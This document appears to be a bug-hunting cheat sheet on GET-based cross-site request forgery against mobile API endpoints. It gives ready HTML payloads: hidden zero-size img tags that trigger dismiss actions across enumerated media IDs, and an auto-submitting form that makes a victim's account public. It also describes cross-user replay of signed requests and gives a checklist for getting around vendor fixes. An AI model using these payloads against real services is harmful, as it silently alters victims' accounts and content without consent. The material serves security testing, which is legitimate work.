# GET-Based CSRF on Mobile API Endpoints

Four variants: zero-click GET CSRF via img, parameterless endpoint CSRF, GET-based dismiss/delete patterns, signed-endpoint cross-user replay.

---

## Variant 1: Zero-Click GET CSRF via img Tag

```html
<img src="https://target.com/media/VICTIM_MEDIA_ID/copyright/dismiss_am/" width="0" height="0" />
<!-- Bulk: enumerate multiple IDs -->
<img src="https://target.com/media/MEDIA_ID_1/copyright/dismiss_am/" />
<img src="https://target.com/media/MEDIA_ID_2/copyright/dismiss_am/" />
```

Silent. SameSite often unset on mobile API cookies → session cookie auto-sent.

---

## Variant 2 & 3: Parameterless Endpoints

Mobile APIs use request signing for parameter-bearing endpoints but skip signing for parameterless state-changing ones (`set_public`, `set_private`, `remove_profile_pic`).

**GET-based (pre-fix):**
```html
<a href="https://api.target.com/api/v1/accounts/set_public/">Click here</a>
```

**POST-based (after fix bypasses GET → 405):**
```html
<form method="POST" action="https://api.target.com/api/v1/accounts/set_public/" id="csrf">
  <input type="submit" value="Click me">
</form>
<script>document.getElementById("csrf").submit();</script>
```

**Pattern:** After vendor patches GET-based CSRF, always re-test with POST. Fix often adds only method restriction, not CSRF token.

---

## Variant 4: Signed-Endpoint Cross-User Replay

App-embedded signing secret not bound to session or user. Capture legitimate signed request, replay with different session cookie → succeeds.

**Fix indicator:** Signature must include `_uid` or equivalent session binding.

---

## Reconnaissance

```bash
# High-value GET state-change patterns:
# /resource/{id}/delete, /dismiss, /remove, /unsubscribe
# /action?id={id}&confirm=true

# Mobile API checklist:
# 1. Proxy app traffic, identify API endpoints
# 2. Test state-changing endpoints without CSRF tokens
# 3. Check if GET performs state changes
# 4. After fix, re-test with POST
# 5. Check if request signing is session-bound or replayable
# 6. Look for parameterless endpoints skipping signing
# 7. Check copyright/DMCA flows, notification dismissal — often added quickly, miss CSRF review
```

## Key Takeaways

- GET CSRF requires no CORS bypass — browser sends cookies automatically
- img variant = zero-interaction; anchor = one click
- Mobile API endpoints often have different controls than web endpoints
- Parameterless endpoints easy to overlook in CSRF protection rollouts
